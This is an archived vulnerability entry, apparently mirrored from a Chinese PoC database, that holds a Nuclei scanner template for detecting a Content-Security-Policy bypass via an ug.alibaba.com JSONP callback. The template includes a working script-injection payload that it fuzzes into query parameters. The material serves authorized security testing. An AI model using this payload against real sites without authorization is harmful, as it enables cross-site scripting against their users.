---
title: 'alibaba-ug-csp-bypass: Content-Security-Policy Bypass - Alibaba UG'
cve: ''
severity: 中危
type: ''
vendor: 阿里云
product: Alibaba UG
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/alibaba-ug-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/MABpu5vXdYqA1Xg0ALXn48pQ26p39U2B_DKrXAzjpZNUvDAy4nDAROBOpycF_PY4tOfoqPVZjNRnCIqVA5NkYWQwNW36D2IzSAjNjLKuAgkgexc
references:
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/
---

# alibaba-ug-csp-bypass: Content-Security-Policy Bypass - Alibaba UG

> 数据来源：[BiuPoC](https://poc.biu.life/ti/MABpu5vXdYqA1Xg0ALXn48pQ26p39U2B_DKrXAzjpZNUvDAy4nDAROBOpycF_PY4tOfoqPVZjNRnCIqVA5NkYWQwNW36D2IzSAjNjLKuAgkgexc) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：Alibaba UG
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: alibaba-ug-csp-bypass

info:
  name: Content-Security-Policy Bypass - Alibaba UG
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,alibaba-ug,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "alibaba.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: alibaba_ug_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://ug.alibaba.com/api/ship/read?callback=alert"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "alibaba_ug_csp_xss == true"
# digest: 4b0a004830460221009dc836d36deb2843779786f061ff991983137f08ffcb7dcf955def46110f862c022100d14cf2f061b332b526b4dbaa68fd7b81cac71ed370a308d9f84dc61f9b47f151:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_alibaba-ug-csp-bypass-content-security-policy-bypass-alibaba-ug.yaml`](../../pocs/2025/2025_alibaba-ug-csp-bypass-content-security-policy-bypass-alibaba-ug.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/alibaba-ug-csp-bypass.yaml
- https://projectdiscovery.io/blog/csp-bypass-dast-nuclei-templates-v10-1-5
- https://nuclei-templates.com/vulnerability/dast/
- https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/
